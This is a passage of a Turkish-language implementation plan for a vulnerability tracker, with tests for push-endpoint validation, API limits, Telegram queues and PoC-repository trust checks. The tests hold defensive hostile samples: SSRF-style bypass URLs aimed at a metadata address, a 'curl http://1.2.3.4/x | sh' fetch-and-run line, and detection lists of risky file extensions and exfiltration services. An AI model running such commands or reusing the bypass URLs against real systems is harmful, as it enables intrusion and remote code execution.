- [ ] **Step 4: Testler geçsin; README "Exploit hızı" bölümünü güncelle; commit:** `"Sonradan güncellenen bültenler yeniden okunur; MSRC toplu güncellemesi ve haber sayfaları"`

**Faz 1 çıkışı:** `data/heimdal.db`'nin kopyasında `repair_levels` bir kez çalıştırılır; beklenen: bu kopyada 212 kayıt düzelir, ikinci çalıştırma `[]` döner, `events` tablosunda yeni `notified=0` satır yok.

---

# Faz 2: Dışarıya açık güvenlik

### Task 8: Push uçları (G1, G3)

**Files:** Modify `core/notifier.py:35-108`, `api/routes/push.py`, `api/app.py`, `deploy/vds/setup.sh` (Caddyfile); Test `tests/test_push_security.py` (yeni), `tests/test_public_mode.py`

**Interfaces:** Produces: `notifier.valid_subscription(sub) -> tuple[str, str, str]` (endpoint, p256dh, auth; hatada `ValueError`), `api.app.MAX_BODY = 16 * 1024`.

- [ ] **Step 1: Başarısız testleri yaz**

```python
import base64, pytest
from core import notifier

K = base64.urlsafe_b64encode(b"\x04" + b"k" * 64).rstrip(b"=").decode()
AU = base64.urlsafe_b64encode(b"a" * 16).rstrip(b"=").decode()
OK = "https://fcm.googleapis.com/fcm/send/1"

@pytest.mark.parametrize("url", [
    "https://evil.example\\.push.apple.com/x", "https://169.254.169.254\\.push.apple.com/latest",
    "https://web.push.apple.com /x", "https://web.push.apple.com\t/x", "https://evil.example#.push.apple.com",
    "http://fcm.googleapis.com/x", "https://fcm.googleapis.com:8443/x", "https://a@fcm.googleapis.com/x"])
def test_bad_endpoints_rejected(url): assert not notifier.allowed_endpoint(url)

def test_good_endpoint(): assert notifier.allowed_endpoint(OK)

@pytest.mark.parametrize("sub", [
    {"endpoint": [OK], "keys": {"p256dh": K, "auth": AU}}, {"endpoint": OK, "keys": {"p256dh": {}, "auth": AU}},
    {"endpoint": OK, "keys": {"p256dh": "!!!", "auth": AU}}, {"endpoint": OK, "keys": {"p256dh": K, "auth": "YQ"}},
    {"endpoint": OK + "x" * 3000, "keys": {"p256dh": K, "auth": AU}}, {"endpoint": OK, "keys": 5}])
def test_malformed_subscription(sub):
    with pytest.raises(ValueError): notifier.valid_subscription(sub)
```

  Ayrıca `test_push_does_not_follow_redirects` (sahte adaptör 302 döner → tek istek, sonuç başarısız), `test_body_limit_413` (TestClient, 17 KB gövde; `Content-Length`'siz akış gövdesi de 413) ve `test_subscribe_malformed_is_400_not_500`.
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula**
  - `allowed_endpoint`: adreste `\`, boşluk veya denetim karakteri varsa ret; sunucu adı `^[a-z0-9.-]+$`; `urllib3.util.parse_url(endpoint).host` aynı ad olmalı.
  - `webpush(..., requests_session=_PUSH_SESSION)`; `_PUSH_SESSION` her isteği `allow_redirects=False` ile yapan `requests.Session` alt sınıfı. 3xx başarısız sayılır.
  - `subscribe` ve `push_subscribe` önce `valid_subscription`'ı çağırır (public moddaki SQL'den önce).
  - Gövde sınırı saf ASGI ara katmanı: `/api/` altında gelen baytları sayar, aşınca 413 `{"detail": "İstek çok büyük"}`. Caddyfile'a `request_body { max_size 64KB }`.
  - `test_public_subscription_cap` geçerli `K`/`AU` anahtarlarıyla güncellenir.
- [ ] **Step 4: Testler geçsin; commit:** `"Güvenlik: push adresi ters bölüyle aşılamaz, yönlendirme izlenmez, gövde sınırı"`

### Task 9: Liste ucu, önbellek ve sızan bilgiler (G2, G4, G5, G6, G7; K15)

**Files:** Modify `api/filters.py`, `api/routes/vulns.py`, `api/guard.py`, `api/app.py`, `api/routes/admin.py`, `api/routes/system.py`; Test `tests/test_api_limits.py` (yeni), `tests/test_public_mode.py`

**Interfaces:** Produces: `filters.KNOWN_SOURCES: frozenset[str]` (`collectors.ALL` adları + `cisa_ssvc`, `shadowserver`, `cna_exploits`), `filters.like(s) -> str` (kaçışlı `%…%`, SQL'de `ESCAPE '\'`), `guard.rate_key(ip) -> str` (IPv4 aynen, IPv6 /64 öneki; `RateLimiter` anahtarı), `ResponseCache(ttl, max_items, max_bytes=32*1024*1024, max_item_bytes=256*1024)`.

- [ ] **Step 1: Başarısız testleri yaz**

```python
import pytest
from api import filters
from api.guard import ResponseCache, rate_key

def test_unknown_source_rejected():
    with pytest.raises(ValueError, match="kaynak"): filters.parse({"sources": "cisa_kev,uydurma"})

def test_sources_query_is_uncorrelated():
    where, _, _ = filters.build(filters.parse({"sources": "cisa_kev,euvd"}))
    assert any("v.cve_id IN (SELECT" in w for w in where)

@pytest.mark.parametrize("p", [{"days": "abc"}, {"min_level": "x"}])
def test_number_errors_are_turkish(p):
    with pytest.raises(ValueError, match="sayı"): filters.parse(p)

def test_cache_byte_limit_and_expiry_eviction():
    c = ResponseCache(ttl=10, max_items=500, max_bytes=100, max_item_bytes=60)
    c.put("a", b"x" * 50, now=0); c.put("b", b"x" * 50, now=0); c.put("c", b"x" * 50, now=1)
    assert c.get("a", now=2) is None and c.get("c", now=2)
    c.put("big", b"x" * 61, now=2); assert c.get("big", now=2) is None
    c.put("d", b"x", now=100); assert c.size == 1

def test_ipv6_prefix(): assert rate_key("2001:db8:1:2::5") == rate_key("2001:db8:1:2:ffff::9") != rate_key("2001:db8:1:3::5")
```

  `tests/test_public_mode.py`'ye: `offset=99999999999999999999` ve 50.001 karakterlik `q` 422; `/docs` yerelde de 404; `X-Real-IP`, `X-Forwarded-For`, `Forwarded`, `Via` taşıyan `/api/settings` isteği 403; public `/api/health` ve `/api/sources` yanıtında ham istisna metni yok ("ayrıntı sunucu günlüğünde"). `test_local_mode_keeps_admin`'deki `/openapi.json` beklentisi 404 olur.
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula.** `parse` kaynakları denetler; sayılar ortak `_int(name, value, lo, hi)`. Kaynak süzgeci `v.cve_id IN (SELECT e.cve_id FROM evidence e WHERE e.source IN (…) AND (…))`. `offset` `le=1_000_000`; `q`, `vendor` en çok 200 karakter. Önbellek anahtarı yalnızca bilinen parametrelerden, sıralı üretilir. FastAPI her modda `docs_url=None, redoc_url=None, openapi_url=None`.
- [ ] **Step 4: Eski ve yeni süzgeç aynı kümeyi versin.** `test_all_real_sources_same_result`: `tests/test_filters.py` fikstüründe tüm `KNOWN_SOURCES` seçiliyken sonuç, eski `EXISTS` sorgusunun sonucuna eşit.
- [ ] **Step 5: Süreyi ölç.** DB kopyasında 17 kaynaklı liste isteği 0,3 sn'nin altında (önce 0,55 sn).
- [ ] **Step 6: Testler geçsin; README güvenlik bölümünü düzelt (CSP hash cümlesi, "ters vekil arkasında `HEIMDAL_PUBLIC=1` şart"); commit:** `"API: kaynak listesi denetlenir, önbellek baytla sınırlı, ham hata metni dışarı çıkmaz"`

---

# Faz 3: Bildirimler

### Task 10: Telegram mesajı kaybolmaz (F1, F8, F10, F12)

**Files:** Modify `core/notifier.py` (`dispatch`), `core/telegram.py:311-402`; Test `tests/test_telegram_queue.py` (yeni)

**Interfaces:**
- Produces: `telegram.queue_events(events, conn) -> int` (kuyruğa yazar, commit etmez); `telegram.flush(conn, now=None) -> int`; `telegram.SendResult(ok: bool, reason: str, status: int | None, retry_after: int | None)` (`send_text` bunu döner; `NamedTuple`). `telegram.notify` kaldırılır. Görev 22 `dispatch`'i tur içinde birden çok kez çağırır.

- [ ] **Step 1: Başarısız testleri yaz**

```python
import pytest
from core import db, notifier, settings, telegram
from core.telegram import SendResult
from tests.test_integrity import CVE

@pytest.fixture
def q(tmp_path, monkeypatch):
    c = db.connect(tmp_path / "q.db")
    vals = {"TELEGRAM_BOT_TOKEN": "1:" + "A" * 35, "TELEGRAM_CHAT_ID": "-1001"}
    monkeypatch.setattr(settings, "get", lambda k: vals.get(k))
    return c

def _event(c):
    db.add_evidence(c, CVE, "cisa_kev", "active", "u")
    c.execute("UPDATE vulns SET e_level=3")
    c.execute("INSERT INTO events(cve_id, old_level, new_level, at, kind) VALUES (?,0,3,?,'level')", (CVE, db.now()))
    c.execute("INSERT INTO push_subscriptions(endpoint, p256dh, auth, min_level, created) VALUES ('e','p','a',3,'x')")
    c.commit()

def waiting(c): return c.execute("SELECT COUNT(*) FROM telegram_outbox").fetchone()[0]

def test_push_failure_keeps_telegram(q, monkeypatch):
    _event(q); sent = []
    monkeypatch.setattr(telegram, "send_text", lambda t, **k: sent.append(t) or SendResult(True, "ok", 200, None))
    monkeypatch.setattr(notifier, "_vapid", lambda: 1 / 0)
    notifier.dispatch(q); assert len(sent) == 1

def test_enqueue_atomic_with_notified(q, monkeypatch):
    _event(q)
    monkeypatch.setattr(telegram, "queue_events", lambda e, c: 1 / 0)
    with pytest.raises(ZeroDivisionError): notifier.dispatch(q)
    q.rollback(); assert q.execute("SELECT notified FROM events").fetchone()[0] == 0

def test_permanent_error_does_not_block_queue(q, monkeypatch):
    telegram.enqueue(q, "bozuk <b"); telegram.enqueue(q, "sağlam"); q.commit(); sent = []
    def send(t, **k):
        if "bozuk" in t: return SendResult(False, "can't parse entities", 400, None)
        sent.append(t); return SendResult(True, "ok", 200, None)
    monkeypatch.setattr(telegram, "send_text", send)
    telegram.flush(q); assert sent == ["sağlam"] and waiting(q) == 0

def test_429_pauses_whole_queue(q, monkeypatch):
    telegram.enqueue(q, "a"); telegram.enqueue(q, "b"); q.commit(); calls = []
    monkeypatch.setattr(telegram, "send_text", lambda t, **k: calls.append(t) or SendResult(False, "429", 429, 600))
    telegram.flush(q); telegram.flush(q); assert calls == ["a"]
```

  Ayrıca `test_flush_commits_per_message` (gönderim sırasında ikinci bağlantı yazabilir; ikinci gönderim `KeyboardInterrupt` verirse ilk mesaj tekrar gitmez), `test_command_failure_not_in_heartbeat` (`handle` içindeki 400 `last_error`'ı değiştirmez), `test_conflict_message_uses_authoritative_source`.
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: `dispatch` sırası:** olayları oku → mesajları hazırla → `UPDATE events SET notified=1` + `queue_events` → **tek commit** → `telegram.flush` → push (kendi `try` bloğunda). `enqueue` commit etmez; mevcut diğer çağıranlar (`maybe_send_digest`) kendi commit'ini yapar.
- [ ] **Step 4: `flush`:** süreç içi `_flush_lock` (alınamazsa 0 döner); mesaj başına commit. 400: `parse_mode`'suz bir kez dene, olmazsa sil ve logla. 429 ve ağ hatası: bekleme tüm kuyruğa (`UPDATE telegram_outbox SET next_at = MAX(next_at, ?)`). `migrate_to_chat_id` gelirse `last_error` = "Grup süper gruba taşındı; yeni kimlik: …".
- [ ] **Step 5:** `last_error`'ı yalnızca `flush` yazar. Çelişki sorgusuna `_SPEAKS_FOR` eklenir, olayın `source`'u öne alınır.
- [ ] **Step 6: Mevcut `tests/test_telegram.py` sahte `send_text` dönüşlerini `SendResult`'a çevir; testler geçsin; commit:** `"Telegram: olay ve kuyruk tek işlemde yazılır; kalıcı hata ve 429 kuyruğu bozmaz"`

### Task 11: Durum mesajı ve sağlık uyarıları (F2, E5, E6)

**Files:** Modify `api/routes/system.py`, `core/scanner.py:63-76`, `core/heartbeat.py`; Test `tests/test_heartbeat.py` (yeni), `tests/test_telegram.py:86-120`

**Interfaces:** Produces: `health_state(scanner)["issues"]: list[{"key": str, "text": str}]`; `problems` ve `warnings` metin listeleri aynen kalır. Anahtarlar: `db`, `scan_dead`, `scan_stalled`, `scan_failures`, `stale:<kaynak>`, `never_ok:<kaynak>`, `telegram`, `disk_low`, `backup`, `maintenance`. `heartbeat.compose(state, counts, prev: frozenset | None) -> (text, silent, keys)`.

- [ ] **Step 1: Başarısız testleri yaz**

```python
from core import heartbeat

def st(*issues, ok=True):
    return {"ok": ok, "problems": [], "warnings": [t for _, t in issues], "last_finished": None,
            "issues": [{"key": k, "text": t} for k, t in issues]}

def test_same_issue_with_changing_number_is_silent():
    _, s1, prev = heartbeat.compose(st(("stale:cisa_kev", "KEV 5 saattir güncellenemedi")), {}, frozenset())
    _, s2, prev = heartbeat.compose(st(("stale:cisa_kev", "KEV 6 saattir güncellenemedi")), {}, prev)
    assert (s1, s2) == (False, True)

def test_new_issue_is_loud_partial_recovery_silent_full_recovery_loud():
    a, b = ("stale:a", "a"), ("disk_low", "b")
    _, _, p = heartbeat.compose(st(a), {}, frozenset())
    _, s, p = heartbeat.compose(st(a, b), {}, p); assert s is False
    _, s, p = heartbeat.compose(st(b), {}, p); assert s is True
    t, s, p = heartbeat.compose(st(), {}, p); assert s is False and "giderildi" in t
```

  Ayrıca `test_heartbeat_reports_db_failure` (`db.connect` hata verir → mesajda "veritabanı"), `test_health_warns_on_backup_error_and_old_backup` (hata veya son yedek 48 saatten eski), `test_never_ok_source_warns_after_a_day`, `test_failed_backup_retried_hourly`, `test_telegram_error_not_sent_to_telegram` (`telegram` anahtarı grup mesajına girmez, `/api/health`'te kalır).
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula.** `source_counts()` hatası boş sayaçla geçilir; `loop` içindeki `configured()` de `try` içinde. `never_ok` için ilk görülme zamanı `feed_items('heimdal', 'first_error:<kaynak>')`. `scanner.maintenance_error` eklenir. `backup_error`, `last_finished`, `last_backup` alanları korunur. Arayüzdeki tarama durumu `warnings`'i tooltip'te gösterir.
- [ ] **Step 4: Testler geçsin; commit:** `"Durum mesajı aynı sorunda bir kez ses çıkarır; veritabanı ve yedek arızası bildirilir"`

### Task 12: Bildirim ve bot mesajlarının içeriği (F3, F4, F5, F6, F7; K8, K9)

**Files:** Modify `core/notifier.py`, `core/telegram.py`, `core/telegram_bot.py`, `core/exploitability.py`, `web/sw.js`, `web/nasil.html:266`; Test `tests/test_message_content.py` (yeni), `tests/js/sw.test.js` (yeni), `tests/test_ui_state.py`

**Interfaces:**
- Consumes: `filters.like` (Görev 9).
- Produces: `exploitability.raised_since(conn, since_iso) -> dict[str, int]` (CVE → o sürede yükseldiği ve hâlâ sahip olduğu seviye; `db.LISTED`, CVE başına bir kez, `min(en yüksek olay seviyesi, güncel seviye)`, 0 olan atlanır). Görev 26 `/api/stats` için kullanır. `notifier.summary_url(levels) -> str`.

- [ ] **Step 1: Başarısız testleri yaz**

```python
from core import db, notifier, telegram_bot
from core.exploitability import raised_since
from tests.test_integrity import CVE, dbx  # noqa: F401

def e(n, lvl, exposure=None):
    return {"cve_id": f"CVE-2026-{n}", "new_level": lvl, "vendor": "V", "product": "P", "title": "T", "at": db.now(),
            "exposure": exposure, "why": None}

def test_payload_urgent_flag():
    assert notifier._payloads([e(1001, 3, "open")])[0]["urgent"] is True
    assert notifier._payloads([e(1001, 2)])[0]["urgent"] is False
    assert notifier._payloads([e(1000 + i, 1) for i in range(5)] + [e(1009, 3)])[0]["urgent"] is True

def test_summary_link_matches_levels():
    url = notifier._payloads([e(1000 + i, 2 if i else 1) for i in range(5)])[0]["url"]
    assert url == "/?levels=2,1&date_field=change&days=1&sort=changed"

def test_raised_since_uses_current_level_once(dbx):
    db.ensure_vuln(dbx, CVE); dbx.execute("UPDATE vulns SET e_level=2")
    for a, b in ((0, 1), (1, 3)):
        dbx.execute("INSERT INTO events(cve_id, old_level, new_level, at, kind) VALUES (?,?,?,?,'level')", (CVE, a, b, db.now()))
    assert raised_since(dbx, "2000-01-01T00:00:00Z") == {CVE: 2}

def test_vendor_word_boundary_and_escape(dbx):
    for i, (v, p) in enumerate([("SAP SE", "NetWeaver"), ("Facebook", "WhatsApp")]):
        db.ensure_vuln(dbx, f"CVE-2026-200{i}")
        dbx.execute("UPDATE vulns SET vendor=?, product=?, e_level=3 WHERE cve_id=?", (v, p, f"CVE-2026-200{i}"))
    assert "Facebook" not in telegram_bot.vendor_reply(dbx, "sap", None)
    assert "eşleşen" in telegram_bot.vendor_reply(dbx, "%%", None)
```

  Ayrıca `test_cve_reply_mentions_not_trending` (`seen_24h=1`, `trending_at` boş → "Gündemde" yok, "1 kişi bahsetti" var), `test_digest_counts_match_stats`, `test_vulncheck_only_line` ("resmî doğrulama yok"), `test_missing_record_line` ("CVE Program'da kaydı yok"), `test_push_trend_says_people` ("kişi"). `sw.test.js`: sahte `self` ile `push` olayı; `urgent: true` → `requireInteraction === true`; başlık desenine bakılmaz.
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula.** Telegram ve push özeti `summary_url` kullanır. `/vendor` önce kelime başı eşleşmesi dener (ad `q` ile başlıyor ya da `q`'dan önce harf/rakam yok), sonuç yoksa içerme aramasına düşer ve "ad içinde geçenler" yazar; argüman 60 karakterde kesilir. Özet ve `/durum` `raised_since` kullanır, toplamlar `db.LISTED` ile sayılır.
- [ ] **Step 4: Testler geçsin; commit:** `"Bildirim içeriği: doğru bağlantı, güncel seviye, gündem tanımı, üretici araması"`

### Task 13: Push aboneliğinin yaşam döngüsü (F9)

**Files:** Modify `core/notifier.py` (`dispatch`, `_record`), `api/routes/push.py`, `web/index.js:855-925`, `web/sw.js`; Test `tests/test_push_lifecycle.py` (yeni), `tests/js/push.test.js` (yeni)

**Interfaces:** Produces: `POST /api/push/renew {"old_endpoint": str, "subscription": {...}} -> {"ok": true}` (eski kaydın `min_level` ve `notify_trending` değerleri taşınır, eski kayıt silinir; eski yoksa 404); `POST /api/push/status {"endpoint": str} -> {"known": bool, "min_level": int | null, "notify_trending": bool}`.

- [ ] **Step 1: Başarısız testler.** `test_single_round_counts_one_failure`: bir abonenin 6 işi 503 alır → `fail_count == 1`, abonelik durur; bir iş bile başarılıysa sayaç 0. `test_renew_carries_preferences`; `test_renew_unknown_is_404`. `push.test.js`: `status.known=false` → arayüz yeniden kaydeder; `register` reddedilirse `pushEnable.disabled === true` ve panelde "Bu tarayıcıda bildirim kullanılamıyor".
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula.** `dispatch` sonuçları abone başına toplar. Sayfa açılışında abonelik varsa `/status` sorulur; bilinmiyorsa kayıtlı eşikle sessizce yeniden kaydedilir; `applicationServerKey` sunucununkinden farklıysa abonelik iptal edilip yenilenir. `sw.js`'ye `pushsubscriptionchange` → `/api/push/renew`. Eşik değişince "Eşik kaydedildi"; test hatasında JSON yerine `detail`.
- [ ] **Step 4: Testler geçsin; commit:** `"Push aboneliği: tek kötü turda silinmez, arayüz sunucudaki durumu gösterir"`

### Task 14: Bot komut hijyeni (F11)

**Files:** Modify `core/telegram_bot.py:76-79, 253-360`; Test `tests/test_telegram.py`

- [ ] **Step 1: Başarısız testler.** `test_old_command_ignored` (`message.date` 11 dk önce → cevap yok), `test_command_for_other_bot_ignored` (`/help@BaskaBot`), `test_command_rate_limit` (bir dakikada 7. komuta cevap yok), `test_digest_window_crosses_midnight` (`TELEGRAM_DIGEST_HOUR=23`, 00:30 → gönderilir, bir kez, dünkü gün işaretiyle).
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula.** `parse_command` `(komut, argüman, hedef_bot | None)` döner; bot adı `getMe`'den bir kez alınır. Sabitler: `COMMAND_MAX_AGE = 600`, `COMMANDS_PER_MINUTE = 6`.
- [ ] **Step 4: Testler geçsin; commit:** `"Bot: eski, başka bota yazılmış ve çok sık komutlara cevap vermez"`

---

# Faz 4: Kaynakların doğruluğu

### Task 15: PoC analizinde hata, sıra ve hız (D1, D4, D5, D9, D10)

**Files:** Modify `collectors/poctrust.py`, `core/db.py` (indeks, onarım), `core/poctrust.py` (`repo_root`), `api/filters.py:269-275`, `api/routes/vulns.py`; Test `tests/test_poctrust_queue.py` (yeni)

**Interfaces:** Produces: `poctrust.RepoError(Exception)`; `poc_repos.retry_at` kolonu; indeks `ix_evidence_url ON evidence(url)`; `repo_root` küçük harfli, sonunda `/` olmayan tek biçim döner. `CLEAR_ERROR_REPOS = 'poctrust-errors:1'` onarımı.

- [ ] **Step 1: Başarısız testleri yaz**

```python
import pytest, requests
from unittest import mock
from collectors import poctrust as pt
from core import db
from core.exploitability import recompute
from tests.test_integrity import CVE, dbx  # noqa: F401

URL = "https://github.com/a/cve-2026-1000"

def _suspicious(c):
    db.add_evidence(c, CVE, "poc_github", "poc", URL, confidence="low")
    c.execute("INSERT INTO poc_repos(url, cve_id, verdict, analyzed_at) VALUES (?,?,'supheli','2026-01-01T00:00:00Z')", (URL, CVE))
    recompute(c, {CVE}, emit_events=False); c.commit()

@pytest.mark.parametrize("exc", [requests.ConnectionError("ağ"), requests.Timeout("t")])
def test_error_keeps_previous_verdict(dbx, monkeypatch, exc):
    _suspicious(dbx)
    monkeypatch.setattr(pt.PocTrustCollector, "analyze_repo", mock.Mock(side_effect=exc))
    pt.PocTrustCollector().run(dbx)
    assert dbx.execute("SELECT verdict FROM poc_repos").fetchone()[0] == "supheli"
    assert dbx.execute("SELECT confidence FROM evidence").fetchone()[0] == "low"
    assert dbx.execute("SELECT COUNT(*) FROM events").fetchone()[0] == 0

def test_apply_verdict_noop_opens_no_transaction(dbx):
    _suspicious(dbx); assert pt.apply_verdict(dbx, URL, "supheli") == set() and not dbx.in_transaction
```

  Ayrıca:
  - `test_401_stops_round`: durum `error`, mesaj "GitHub token geçersiz", depo kaydı değişmez.
  - `test_three_consecutive_network_errors_stop_round`: durum `error`.
  - `test_403_blocked_repo_does_not_stall_queue`: `X-RateLimit-Remaining: 4900` ve gövdede "access blocked" → `kaldirilmis`, sıradaki depo işlenir.
  - `test_unreadable_files_never_trusted`: ağaç var, dosyalar okunamıyor → `guvenilir` değil.
  - `test_queue_new_repos_not_starved`: süresi dolmuş, EPSS'i yüksek 100 depo varken EPSS'siz yeni depo ilk 10'da.
  - `test_shared_repo_verdict_visible_for_all_cves`, `test_apply_verdict_trailing_slash_and_case`.
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula**
  - Hata: karar ve kanıta dokunulmaz; `error` ve `retry_at = şimdi + 6 saat` yazılır, kuyruk `retry_at` geçmemiş olanı atlar. 403/429 yalnızca `X-RateLimit-Remaining: 0`, `Retry-After` veya gövdede "rate limit" varsa `RateLimited`.
  - Kuyruk: bütçenin %50'si son 14 günde görülen ve hiç analiz edilmemiş, %40'ı diğer hiç analiz edilmemişler (mevcut sıra), %10'u süresi dolanlar; boş kalan pay sıradakine geçer. Durum mesajında bekleyen sayısı ve tahmini gün.
  - `apply_verdict`: `url = ? OR (url >= root||'/tree/' AND url < root||'/tree0')`; değişecek satır yoksa `UPDATE` yok. Her depoda `recompute` + `commit` birlikte; ilk ağ isteğinden önce de commit.
  - Kanıt yazılırken GitHub depo adresleri tek biçime getirilir; eski satırlar için onarım `github-url:1` (çakışan satırda `first_seen`'i eski olan kalır). Filtre, rozet ve `first_poc_at` sorgusu `evidence.url = poc_repos.url` üzerinden de eşleşir.
  - Onarım `poctrust-errors:1`: `error IS NOT NULL` satırların `analyzed_at`'i boşaltılır.
- [ ] **Step 4: Testler geçsin; commit:** `"PoC analizi: GitHub hatası kararı değiştirmez; yeni depolar öne geçer; indeksli eşleşme"`

### Task 16: PoC işaretleri, Trickest, Metasploit dos (D6, D7, D8, D11; K6)

**Files:** Modify `core/poctrust.py`, `collectors/trickest.py:15-30`, `collectors/metasploit.py`, `collectors/vulncheck.py:41`, `core/db.py`, `README.md`, `web/nasil.html`; Test `tests/test_poctrust_rules.py` (yeni)

- [ ] **Step 1: Başarısız testleri yaz**

```python
from datetime import datetime, timezone
from collectors import trickest
from core import poctrust as p

NOW = datetime(2026, 12, 28, tzinfo=timezone.utc)
META = {"name": "CVE-2026-1000", "created_at": "2026-01-01T00:00:00Z", "stargazers_count": 3}
OWN = {"created_at": "2020-01-01T00:00:00Z"}
def verdict(paths=(), files=None):
    return p.analyze(META, OWN, [{"type": "blob", "path": x, "size": 10} for x in paths], files or {}, "CVE-2026-1000", NOW)[0]

def test_archives_and_known_installers_alone_are_not_suspicious():
    assert verdict(["lib/mysql-connector.jar"]) == p.BELIRSIZ
    assert verdict(["plugin.zip"]) == p.BELIRSIZ
    assert verdict(files={"README.md": "curl -fsSL https://get.docker.com | sh"}) == p.BELIRSIZ

def test_executables_still_suspicious():
    for f in ("a.exe", "a.dll", "a.msi", "a.scr", "a.hta", "a.lnk", "a.vbs", "a.apk"): assert verdict([f]) == p.SUPHELI

def test_unknown_pipe_shell_in_install_script_is_strong():
    assert verdict(files={"install.sh": "curl http://1.2.3.4/x | sh"}) == p.SUPHELI

def test_pick_files_includes_install_files_and_main_exploit():
    tree = [{"type": "blob", "path": f"u{i}.py", "size": 10} for i in range(12)]
    tree += [{"type": "blob", "path": x, "size": 5000} for x in ("exploit.py", "requirements.txt", "package.json")]
    assert {"exploit.py", "requirements.txt", "package.json"} <= set(p.pick_files(tree))

def test_trickest_rejects_longer_cve_number():
    text = "".join(f"{c} - https://github.com/x/CVE-2019-15107-EXPLOIT\n" for c in ("CVE-2019-1510", "CVE-2019-15107"))
    assert [c for c, _ in trickest.parse(text)] == ["CVE-2019-15107"]
```

  Ayrıca `test_metasploit_dos_is_poc` (`auxiliary/dos/…` → `poc`, diğer `auxiliary` → `weaponized`) ve `test_vulncheck_null_date_added`.
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula.** `STRONG_EXT = (.exe .dll .scr .msi .hta .lnk .vbs .apk .docm .iso)`, `WEAK_EXT = (.zip .jar .so .bin .pyc .rar .7z)`. Bilinen kurulum adresleri: `get.docker.com`, `sh.rustup.rs`, `raw.githubusercontent.com/nvm-sh`, `install.python-poetry.org`, `astral.sh`. README'deki `curl|sh` zayıf; `webhook.site` ve `ngrok` README'de sayılmaz. `MAX_FILES = 12`; önce README, kurulum dosyaları, adında `cve|exploit|poc` geçen kod. Trickest eşleşmesi `re.escape(cve) + r"(?!\d)"`. Onarım `trickest-prefix:1` ilgili `http_cache` satırını siler; `msf-dos:1` mevcut `auxiliary/dos` kanıtlarını `poc` yapar (sessiz); `poctrust-rules:1` yalnızca eski kurala göre `supheli` olanların `analyzed_at`'ini boşaltır.
- [ ] **Step 4: README ve nasil.html'deki güçlü/zayıf işaret listesini eşitle; testler geçsin; commit:** `"PoC işaretleri ayarlandı; Trickest numara öneki ve Metasploit dos modülleri"`

### Task 17: CIRCL KEV listesi ayrı kaynak (D2, D3)

**Files:** Create `collectors/circl_kev.py`; Modify `collectors/circl.py`, `collectors/__init__.py`, `core/provenance.py`, `api/routes/stats.py:90-93`, `core/db.py`, `web/index.js` (`SRC`, `KIND`), `web/nasil.js`, `README.md`; Test `tests/test_circl_kev.py` (yeni)

**Interfaces:** Produces: `CirclKevCollector` (`name="circl_kev"`, `label="CIRCL KEV katalogları"`, `interval_minutes=60`, `snapshot=True`, `min_records=5000`). Kanıt: `url = https://vulnerability.circl.lu/api/kev/<uuid>`, `detail = "KEV kataloğu: <CISA|ENISA|…> (CIRCL)"`.

- [ ] **Step 1: Başarısız testleri yaz**

```python
from collectors.circl_kev import parse_entry

def entry(origin="405284c2-e461-4670-8979-7fd2c9755a60", exploited=True, reason="confirmed", cve="CVE-2026-80325"):
    return {"uuid": "u1", "vulnerability": {"vulnId": cve}, "gcve": {"origin_uuid": origin},
            "status": {"exploited": exploited, "status_reason": reason},
            "timestamps": {"asserted_at": "2026-12-10T00:00:00+00:00"}}

def test_origin_and_confidence():
    r = parse_entry(entry())
    assert (r["cve"], r["confidence"], r["source_date"]) == ("CVE-2026-80325", "high", "2026-12-10")
    assert r["detail"] == "KEV kataloğu: CISA (CIRCL)"
def test_withdrawn_and_non_cve_skipped():
    assert parse_entry(entry(exploited=False, reason="withdrawn")) is None
    assert parse_entry(entry(cve="GHSA-xxxx")) is None
def test_suspected_and_unknown_origin_are_low():
    assert parse_entry(entry(reason="suspected"))["confidence"] == "low"
    assert parse_entry(entry(origin="bilinmeyen"))["confidence"] == "low"
```

  Ayrıca `test_circl_kev_withdrawn_removes_evidence` (ikinci turda `exploited:false` → kanıt silinir, seviye düşer), `test_incomplete_pages_fail` (`metadata.count` ile toplanan sayı tutmazsa tur `error`, silme yok), `test_switch_from_sightings_emits_no_events` (eski `circl` KEV kanıtı olan CVE'de geçiş olay üretmez, seviye arada düşmez).
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula.** `per_page=1000`, sayfalar bitene kadar. `KEV_CATALOGS` tablosu bu dosyaya taşınır. `circl.py`'de KEV kataloğu sighting'i artık kanıt üretmez. Eski `circl` KEV kanıtları, `circl_kev`'in ilk başarılı turunun **aynı işleminde** silinir (`after_sync`), böylece seviye arada düşmez. `provenance.group_of` ve `NOT_CISA` `circl_kev`'i tanır.
- [ ] **Step 4: Testler geçsin; commit:** `"CIRCL KEV katalogları tam liste olarak okunur: geri çekilen kayıt silinir, kurum doğru yazılır"`

### Task 18: CVE kaydı ile NVD'nin birbirini tamamlaması (C2, C3, C7)

**Files:** Modify `collectors/cvelist.py` (`parse_record`, `store_parsed`), `collectors/nvd.py`, `core/db.py` (`vulns.cvss_source`); Test `tests/test_enrichment.py` (yeni)

**Interfaces:** Produces: `vulns.cvss_source` (`'cna' | 'adp' | 'nvd' | NULL`), `db.PLACEHOLDERS = {"n/a", "na", "unknown", "unspecified", "-", ""}`. Görev 25 `PLACEHOLDERS`'ı kullanır.

- [ ] **Step 1: Başarısız testleri yaz**

```python
from collectors.cvelist import parse_record, store_parsed
from collectors import nvd
from tests.test_integrity import CVE, _rec, dbx  # noqa: F401

def row(c): return c.execute("SELECT * FROM vulns WHERE cve_id=?", (CVE,)).fetchone()

def test_reread_na_vendor_keeps_nvd_value(dbx):
    store_parsed(dbx, parse_record(_rec(CVE)))
    dbx.execute("UPDATE vulns SET vendor='apache', product='http server'")
    r = _rec(CVE); r["containers"]["cna"]["affected"] = [{"vendor": "n/a", "product": "n/a"}]
    store_parsed(dbx, parse_record(r))
    assert (row(dbx)["vendor"], row(dbx)["product"]) == ("apache", "http server")

def test_vendor_falls_back_to_adp():
    r = _rec(CVE); r["containers"]["cna"]["affected"] = [{"vendor": "n/a", "product": "n/a"}]
